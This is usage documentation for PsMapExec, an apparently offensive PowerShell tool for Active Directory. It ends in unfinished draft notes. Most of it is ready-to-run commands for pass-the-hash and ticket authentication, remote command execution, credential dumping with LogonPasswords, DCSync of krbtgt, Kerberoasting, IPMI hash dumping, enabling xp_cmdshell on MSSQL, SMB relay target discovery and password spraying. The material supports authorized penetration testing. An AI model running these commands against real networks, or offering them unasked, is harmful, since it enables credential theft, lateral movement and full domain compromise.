# Contents

## Contents

| Section | Link |
|--------|------|
| Command Execution | [Jump](#command-execution) |
| DCSync             | [Jump](#dcsync) |
| Inject             | [Jump](#inject) |
| GenRelayList / SMB Signing | [Jump](#genrelaylist--smb-signing) |
| IPMI               | [Jump](#ipmi) |
| Kerberoast         | [Jump](#kerberoast) |
| MSSQL              | [Jump](#mssql) |
| Session Hunter     | [Jump](#session-hunter) |
| Spray              | [Jump](#spray) |


# Command Execution

## Command Execution Methods

The following methods support command execution and running modules on target systems:

* MSSQL
* SMB
* SessionHunter
* WinRM
* WMI

### Authentication Types

When `-Command` and `-Module` are omitted, PsMapExec will simply check the provided or current user credentials against the specified target systems for administrative access over the specified method.

```powershell
# Current user
PsMapExec [Method] -Targets All

# With Password
PsMapExec [Method] -Targets All -Username [Username] -Password [Password]

# With Hash
PsMapExec [Method] -Targets All -Username [Username] -Hash [NTLM/RC4/AES256]

# With Ticket
PsMapExec [Method] -Targets All -Ticket [doI.. OR Path to ticket file]

# Local Authentication (WMI and MSSQL only) (Password Auth only)
PsMapExec WMI -Targets All -Username Administrator -Password Password -LocalAuth
```

### Command Execution

All currently supported command execution methods support the `-Command`  parameter. The command parameter can be appended to the above Authentication Types to execute given commands as a specified or current user.

```powershell
PsMapExec [Method] -Targets All -Command "whoami"
```

### Module Execution

All currently supported command execution methods support the `-Module`  parameter. The module parameter can be appended to the Authentication Types to execute given modules as a specified or current user.

```powershell
# Syntax example
PsMapExec [Method] -Targets All -Module [Module]

# Command Example
PsMapExec WMI -Targets All -Module LogonPasswords
```

&nbsp;

&nbsp;

# DCSync

Performs DCSync against specified domain controllers. Output for each system is stored in `$pwd\PME\DCSync\DCSync_Full_Dump` unless a specific user is targeted in which case data is stored in `$pwd\PME\DCSync\DCSync_User_Dump`

```powershell
# Target a specific DC
PsMapExec dcsync -Targets DC01.security.local -ShowOutput

# Target all DCs (Syncs all accounts, noisy)
PsMapExec dcsync -Targets DC -ShowOutput
```

It is also possible to only sync a single user. It is highly recommended to ensure when doing so, to append the domain netbios name to the username.


```powershell
PsMapExec dcsync -Targets DC01 -option "dcsync:security\krbtgt" -ShowOutput
```


&nbsp;

&nbsp;

# Inject

A simple method, Inject is used to inject a kerberos ticket in memory. There are two primary reasons for performing this method:


* You do not have any kerberos tickets already in memory, for example when working from a non-domain joined system
* You wish to revert to different "credentials" after performing impersonation in PsMapExec

### Ticket

A base64 encoded Kerberos ticket can be supplied to the `-Ticket` parameter either directly into the console or can be loaded from file.


```powershell
PsMapExec Inject -Ticket "doIhsj..."
PsMapExec Inject -Ticket "C:\ticket.txt"
```

### Username and Hash

A username and hash combination can also be provided for authentication. The following hashes are currently accepted:

* RC4 / NT
* NTLM
* AES256 HMAC&#x20;


```powershell
PsMapExec Inject -Username [User] -Hash [Hash] -Domain [Domain]
```

### Username and Password

Traditional username and password combination is also supported.


```powershell
PsMapExec Inject -Username [User] -Password [Password] -Domain [Domain]
```



&nbsp;

&nbsp;


# GenRelayList / SMB Signing

PsMapExec supports SMB signing checks to determine which specified targets have signing enabled

Output for systems which do not require SMB signing will be stored in `$pwd\PME\SMB\SigningNotRequired.txt`

### Optional Parameters

| Parameter     | Value  | Description                                      |
|--------------|--------|--------------------------------------------------|
| `-Domain`     | Domain | Set the Domain for which to run against         |
| `-SuccessOnly`| N/A    | Only shows results where SMB signing is not required |


### Usage

```powershell
PsMapExec GenRelayList -Targets All
```

By default, the results are parsed and a list of hostnames are written to disk in the PME folder for all hosts which do not require signing.


&nbsp;

&nbsp;

# IPMI

IPMI is now supported. This method will attempt to dump hashes to vulnerable IPMI servers. By default, a built in user list is used unless specified in which case a user list can be queried from the domain

Successful hash output is written to `$PWD\PME\IPMI`



### Optional Parameters

| Parameter      | Value           | Description                                              |
|----------------|----------------|----------------------------------------------------------|
| `-Domain`      | Domain          | Target domain to grab targets or a user list from        |
| `-SuccessOnly` | N/A             | Shows only successful attempts to console                |
| `-Option`      | IPMI:DomainUsers| Uses domain users as a user list against IPMI targets    |
| `-Option`      | IPMI:admin      | Specify a single username to try against IPMI targets    |


Standard targeting user the built in user list

```powershell
PsMapExec IPMI -Targets [Targets]
```


Using a list of domain users as a user list, targeting all domain joined systems

```powershell
PsMapExec IPMI -Targets All -Option IPMI:DomainUsers
```


&nbsp;

&nbsp;

# Kerberoast

PsMapExec will now perform kerberoasting. By default, all kerberoastable users are obtained and written to file. All hashes are output to file and split into each file depending on the associated encryption.

Output is stored in: `$PWD\PME\Kerberoast`

### Optional Parameters

| Parameter      | Value              | Description                                                   |
|----------------|--------------------|---------------------------------------------------------------|
| `-Domain`      | Domain             | Set the Domain for which to run against                       |
| `-Option`      | Kerberoast:USER    | Specify a single user to roast rather than all candidate users|
| `-ShowOutput`  | N/A                | Displays hash output to the console                           |

&nbsp;

Obtain all Kerberoastable users from target domain

```powershell
PsMapExec kerberoast -Domain north.sevenkingdoms.local
```


Single user specification

```powershell
PsMapExec Kerberoast -Option Kerberoast:USER
```


# MSSQL



<div style="border:1px solid orange; padding:10px; background-color:#fff3cd; color:#856404; border-radius:4px;">
<strong>Note:</strong> This method is currently under going a rework.</div>


### **Description**


PsMapExec has incorporated support for the MSSQL method, representing a recent addition to its feature set. It is important to acknowledge that this functionality is still in its early stages and may exhibit occasional bugs and inaccuracies. Upcoming revisions are aimed at refining the MSSQL method, with a focus on introducing modules for tasks such as credential retrieval from databases, privilege escalation, and various other attack vectors.

### Authentication Types

The MSSQL module supports the following authentication types

```powershell
# Current user
PsMapExec MSSQL -Targets All

# With Username and Password (Domain authentication)
PsMapExec MSSQL -Targets All -Username [Username] -Password [Password]

# Local Authentication (Authenticates through SQL Server login)
PsMapExec MSSQL -Targets All -Username SA -Password Password123 -LocalAuth
```

### Status messages

Status messages are returned to the console to indicate what level of access we may have to a specified instance.

```powershell
[+] ACCESSIBLE INSTANCE # The instance is accessible, without sysadmin rights
[-] ACCESS DENIED       # Access is denied to the instance
[+] SYSADMIN            # You are a sysadmin on the instance, try executing commands
```

### Command Execution

If you have sysadmin rights you can supply the `-Command` parameter to PsMapExec. ***xp\_cmdshell*** needs to be enabled to perform command execution, if it is not, PsMapExec will attempt to enable it and, after doing so will revert xp\_cmdshell to its original state.

```powershell
PsMapExec MSSQL -Targets All -Command "whoami"
```


&nbsp;

&nbsp;

# Session Hunter

PsMapExec supports Leo4j's [Invoke-SessionHunter](https://github.com/Leo4j/Invoke-SessionHunter). The SessionHunter method identifies systems with privileged or administrative user sessions, checks whether the current or provided user credentials have administrative access, and, if so, continues with command execution.&#x20;

This is an ideal method through which to filter target acquisition to isolate only the most pertinent targets.

### Optional Parameters

| Parameter      | Value       | Description                                                   |
|----------------|-------------|---------------------------------------------------------------|
| `-SuccessOnly` | N/A         | Only shows targets successful and relevant results           |
| `-Domain`      | [Domain]    | Set the Domain for which to run against                      |
| `-Command`     | [Command]   | Will execute commands over WMI on candidate systems          |
| `-Module`      | [Module]    | Will execute specified modules over WMI on candidate systems |

&nbsp;


### Usage

```powershell
# Without command execution (Check Access)
PsMapExec SessionHunter -Targets [Targets]

# With command execution
PsMapExec SessionHunter -Targets [Targets] -Command "whoami"

# With modules
PsMapExec SessionHunter -Targets [Targets] -Module [Module]
```


&nbsp;

&nbsp;


# Spray

The spray module provides different password spraying techniques. PsMapExec takes into account the default domain policy's account lockout threshold to prevent user account lockouts. However, it does not consider fine-grained password policies. It's advisable to assess whether such policies are in place within the environment to avoid potentially locking out a significant number of user accounts.


## Usage

### Targets
When using the Spray method, the `-Targets` parameter is used to specify which accounts to perform password spraying on. Specifying "all" we spray all enabled user accounts in the domain. Otherwise, any other value will be treated as a group name. When `-Targets` is omitted, PsMapExec will spray all enabled active directory accounts.

```powershell
PsMapExec Spray -Targets all              # Sprays all users
PsMapExec Spray -Targets "C:\Users.txt"   # Sprays users from list (SamAccountNames)
PsMapExec Spray -Targets "AdminCount=1"   # Sprays targets with AdminCount=1
PsMapExec Spray -Targets "Group Name"     # Sprays members of group
```

### Hash
Hash authentication supports RC4/NT, NTLM and AES256 hashes

```powershell
PsMapExec Spray -SprayHash [RC4]
PsMapExec Spray -SprayHash [AES256]
PsMapExec Spray -SprayHash [NTLM]
```

### Password

```powershell
PsMapExec Spray -SprayPassword [Password]
```

### AccountAsPasswords

Sets the password to the username value.

```powershell
PsMapExec Spray -AccountAsPassword
```

### EmptyPassword

Authentication attempts are performed with empty password values.

```powershell
PsMapExec Spray -EmptyPassword
```

### Pre2k

Sprays for Pre2k computer accounts.

```powershell
PsMapExec Spray -Pre2k
```

### SuccessOnly

Displays only successful authentication attempts.

```powershell
PsMapExec Spray -SprayPassword [Password] -SuccessOnly
```

## Output
bla bla

- Cross Domain Authentication spraying
- Optional params such as -Success and -Domain
- Anything else?
- Spraying AES128 and AES256 is redundent as the keys are unique as I think its based on username being a salt in the key?
